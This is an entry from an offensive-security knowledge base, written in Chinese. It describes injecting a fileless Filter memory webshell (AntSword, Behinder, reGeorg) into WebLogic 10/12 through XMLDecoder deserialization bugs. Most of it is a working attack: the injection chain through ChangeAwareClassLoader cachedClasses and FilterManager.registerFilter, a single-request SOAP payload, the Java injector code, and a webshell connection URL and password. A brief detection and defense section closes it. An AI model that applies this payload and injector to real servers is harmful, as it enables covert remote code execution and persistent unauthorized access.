---
id: web-java-component-weblogic-filter-memshell-universal-cachedclasses-registerfilter
title: WebLogic Filter 内存马通用注入：ChangeAwareClassLoader cachedClasses 预置类 + FilterManager.registerFilter，10/12 单包 hex 动态加载蚁剑/冰蝎/reGeorg
type: scenario
domain: web
path: web/java/component/weblogic
technique: weblogic-filter-memshell-cachedclasses-registerfilter
tags:
- weblogic
- memshell
- filter
- xmldecoder
- classloader
- cve-2017-10271
- cve-2019-2725
- fileless
cve:
- CVE-2017-3506
- CVE-2017-10271
- CVE-2019-2725
severity: critical
confidence: medium
status: verified
created: '2026-11-16'
updated: '2026-11-16'
affected_versions: WebLogic 10.3.6、12.1.3（原文测试版本；作者称两版本附近基本适用，12.2.1.4 之后不能用该方式构造，未实测）
verification:
  verified_by: verifier-V878
  verified_at: '2026-11-16T22:43:39+08:00'
  notes: 已对照原文与图01-59核对：FilterManager.registerFilter、ChangeAwareClassLoader.loadClass 先查 cachedClasses（img48）、12 反射 connectionHandler→request 字段取 ServletRequestImpl/context、10 强转 ServletRequestImpl 反射 context 字段（img50-52）、context.classLoader→cachedClasses put+registerFilter 调用（img49/53）、Unsupported major.minor 52.0（img54）、URLClassLoader file:///tmp jar 方式（img55/57）、CoordinatorPortType?size=123+antSword CUSTOM 密码qing111连接成功（img59）均一致。已修正：原稿误称12链走 HttpConnectionHandler#getServletRequest（实为反射 request 字段）、误称双层 DefiningClassLoader（内层为反射容器classloader继承链 defineClass）、12.2.1.4 表述加原文未实测口径，PoC注明 className 需与 cachedClasses key 一致。边界：与 web-java-component-weblogic-cve-2017-10271-antsword-filter-memshell（GUI工具用法）同场景不同层，本卡补内部实现+10/12单包通用构造，交叉引用已建，判并列保留。affected_versions 按原文测试版本10.3.6/12.1.3与适用边界设置。未验证点：未复跑注入；『内存马卸载需重启』为通用结论；另13张servlet远端图未下载不影响本卡。
url: /docs/web/java/component/weblogic/web-java-component-weblogic-filter-memshell-universal-cachedclasses-registerfilter/
draft: false
kb_aliases:
- WebLogic 内存马实现
- ChangeAwareClassLoader cachedClasses
- FilterManager registerFilter
- WebLogic 10 12 通用内存马
- 单包 hex 动态注入内存马
- wls-wsat 内存马
---

## 一句话结论

在 WebLogic 10/12 的 XMLDecoder 反序列化入口下，可先按当前线程 `getCurrentWork()` 分流拿到 `WebAppServletContext`（10 强转 `ServletRequestImpl` 取 context，12 反射 `connectionHandler`→`HttpConnectionHandler` 取 request 再取 context），从 context 的 `classLoader` 字段拿到容器 `ChangeAwareClassLoader`；把恶意 Filter 类（蚁剑/冰蝎/reGeorg 壳）用 `defineClass` 加载后 `put` 进其 `cachedClasses`（ConcurrentHashMap），再反射 `FilterManager.registerFilter` 注册到指定 URL，即完成无文件 Filter 内存马注入。把注入器与马类都转成 hex、经 `weblogic.utils.Hex.fromHexString` 传入，可实现 10/12 通用、一个请求动态加载任意内存马的「单包」注入。

## 原理

- **FilterManager 管理 Filter**：WebLogic 用 `weblogic.servlet.internal.FilterManager` 管理容器内 Filter，`registerFilter` 负责注册，实例化时按 ClassName 通过容器 classloader 查找 Class。注册只接受类名，因此需要先让 classloader 能命中恶意类。
- **cachedClasses 命中即返回**：WebLogic 容器 classloader `weblogic.utils.classloaders.ChangeAwareClassLoader` 的 `loadClass` 首先在 `cachedClasses`（`ConcurrentHashMap<String, Class>`）中按类名查找，命中则直接返回该 Class，不再读磁盘/JAR。因此「向 cachedClasses put 恶意 Class」等价于把内存马类注入容器。
- **注入链**：反序列化执行注入类 → 取当前线程 `ExecuteThread.getCurrentWork()` → 分流拿 context（10：强转 `ServletRequestImpl` 后反射其 `context` 字段；12：反射 `ContainerSupportProviderImpl$WlsRequestExecutor.connectionHandler` 得 `HttpConnectionHandler`，再反射其 `request` 字段得 `ServletRequestImpl` 后反射 `context` 字段）→ 反射 context 的 `classLoader` 字段得到 `ChangeAwareClassLoader` → 反射 `cachedClasses` 字段 → 用 `defineClass` 把恶意 Filter 字节码变成 Class 并 `put(className, class)` → 反射 `context.getFilterManager().registerFilter(...)` 注册。
- **为什么 10/12 要分流**：两个版本 `getCurrentWork()` 返回类不同（10 为 `ServletRequestImpl`，12 为 `ContainerSupportProviderImpl$WlsRequestExecutor`），按类名包含 `ContainerSupportProviderImpl` 判断即可共用一套注入类；取到 context 后 Filter 注入流程两版本一致。
- **单包 hex 动态注入**：外层用 `weblogic.utils.Hex.fromHexString`（容器自带 hex 解码）把「Filter 注入器类」字节码还原后交给 `DefiningClassLoader#defineClass` 加载；注入器内部再通过反射容器 classloader 继承链上的 `defineClass` 加载第二个参数传入的「蚁剑/冰蝎/哥斯拉/reGeorg 马类」hex。一个 XML 请求即可完成两类加载，避免负载均衡环境下向多台机器重复上传 jar/class 文件。
- **已知坑**：恶意类编译 JDK 版本高于目标服务器 JDK 时报 `Unsupported major.minor version 52.0`（JDK 8 编译 vs JDK 7 运行），需用低版本 JDK 编译；内存马卸载需重启 WebLogic 进程。

## 触发条件

- 目标存在 XMLDecoder 反序列化入口（wls-wsat CVE-2017-3506/10271、CVE-2019-2725 的 _async 等），能执行任意 Java 代码。
- 目标为 WebLogic 10.x / 12.1.x 一线（上下文获取方式与版本相关，原文称 12.2.1.4 之后不能用该方式构造，未实测）。
- 恶意 Filter 类需与目标 JDK 兼容（低版本编译）。
- 攻击者能用 XMLDecoder 构造 `java.lang.Class`/反射/`DefiningClassLoader` 等调用（或直接用工具生成等价 payload）。

## 利用步骤

1. 编写 Filter 注入类：`doFilter` 中判断请求参数/特征命中后执行内存马逻辑并回写响应，否则 `chain.doFilter` 放行；注入类 `say(String hex)` 方法中完成上下文获取、cachedClasses put 与 registerFilter。
2. 编写目标内存马类（蚁剑/冰蝎/哥斯拉/reGeorg 适配的 Filter），单独编译为低版本 class。
3. 把两个类分别转成 hex 字符串，通过 `weblogic.utils.Hex.fromHexString` 转 byte[]，`DefiningClassLoader#defineClass` 加载注入器类并 `newInstance` 调用其 `say`，第二个 hex 作为参数传入（原文 payload 中 `<string>11111</string>` 即占位马类 hex）。
4. 通过 wls-wsat 端点（如 `/wls-wsat/CoordinatorPortType`）发送 WorkContext SOAP 请求，注入器在目标 JVM 内完成 cachedClasses put 与 registerFilter。
5. 用蚁剑以 CUSTOM 类型连接注册的 URL（原文连接 `http://<ip>:7001/wls-wsat/CoordinatorPortType?size=123`，密码 `qing111`，编码 UTF8）验证命令执行与文件管理；neo-ReGeorg 同样以该 URL 作为代理入口。
6. 清理：重启 WebLogic 进程（内存马仅存在于进程内）。

## PoC

```xml
<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/">
  <soapenv:Header>
    <work:WorkContext xmlns:work="http://bea.com/2004/06/soap/workarea/">
      <java>
        <void class="weblogic.utils.Hex" method="fromHexString" id="cls">
          <string>HEX_FILTER_INJECTOR_CLASS</string>
        </void>
        <void class="org.mozilla.classfile.DefiningClassLoader">
          <void method="defineClass">
            <string>com.example.weblogic12_filterShell</string>
            <object idref="cls"/>
            <void method="newInstance">
              <void method="say" id="result">
                <string>HEX_ANTSWORD_FILTER_CLASS</string>
              </void>
            </void>
          </void>
        </void>
      </java>
    </work:WorkContext>
  </soapenv:Header>
  <soapenv:Body/>
</soapenv:Envelope>
```

注入器类核心逻辑（原文调试确认）：

```java
ExecuteThread et = (ExecuteThread) Thread.currentThread();
WorkAdapter wa = et.getCurrentWork();
ServletContext ctx;
if (wa.getClass().getName().contains("ContainerSupportProviderImpl")) {
    Field cf = wa.getClass().getDeclaredField("connectionHandler");
    cf.setAccessible(true);
    HttpConnectionHandler h = (HttpConnectionHandler) cf.get(wa);
    Field rf = h.getClass().getDeclaredField("request");
    rf.setAccessible(true);
    ServletRequestImpl req = (ServletRequestImpl) rf.get(h);
    ctx = req.getContext();
} else {
    ServletRequestImpl req = (ServletRequestImpl) wa;
    ctx = req.getContext();
}
Field clf = ctx.getClass().getDeclaredField("classLoader");
clf.setAccessible(true);
ClassLoader cl = (ClassLoader) clf.get(ctx);
Field ccf = cl.getClass().getDeclaredField("cachedClasses");
ccf.setAccessible(true);
ConcurrentHashMap map = (ConcurrentHashMap) ccf.get(cl);
Class evil = /* defineClass 后得到的恶意 Filter 类 */;
map.put(evil.getName(), evil);
Object fm = ctx.getClass().getDeclaredMethod("getFilterManager").invoke(ctx);
// 反射 FilterManager#registerFilter(name, className, url, ...) 注册；className 需与 cachedClasses 中 put 的 key 一致
```

原替代做法：先用 `URLClassLoader` 加载上传到目标的 `file:///tmp/update.jar`（`loadClass("weblogicupdate").newInstance()`），适合单机环境；hex 单包方案适合负载均衡多实例。

## 变体与关联

- 工具化实现（GUI 一键注入蚁剑 Filter 马）见 `web-java-component-weblogic-cve-2017-10271-antsword-filter-memshell`；本卡是其内部实现与通用/单包构造。
- URLClassLoader + jar 上传方式：`file:///tmp/update.jar` + `loadClass` + `newInstance`，原文曾用于注入与 neo-ReGeorg 正向代理（jar 内含 `weblogicupdate` 类）。
- 命令回显的上下文获取（同一 `getCurrentWork` 分流逻辑）见 `web-java-component-weblogic-xmldecoder-universal-echo-servletresponse`。
- 其他容器 Filter 内存马的内部结构可参考 `web-java-classloader-websphere-filter-memshell-chaincache-filterwrappers`、`web-java-component-resin-filter-memshell-internal-maps`。
- WebLogic Servlet 内存马（`servletMapping.put(URLMatchHelper)` 或 `registerServlet`）原文只给出调试路径与构造要点，未展示完整成功注入，本卡不展开。

## 检测与防御

- 修复 wls-wsat/异步组件反序列化漏洞，限制 `/wls-wsat/*` 对外可达。
- 检测内存马痕迹：`ChangeAwareClassLoader.cachedClasses` 中出现无对应磁盘 class 的类、`FilterManager` 注册了无 web.xml 来源的 Filter、`/wls-wsat/*?size=` 等可疑请求参数。
- WAF 拦截 XMLDecoder 特征（`DefiningClassLoader`、`weblogic.utils.Hex`、`fromHexString`、大段 hex）。
- 以进程重启作为临时清理手段，并保留 JVM 内存镜像取证；部署 RASP/EDR 监控 defineClass 与反射注册 Filter 行为。
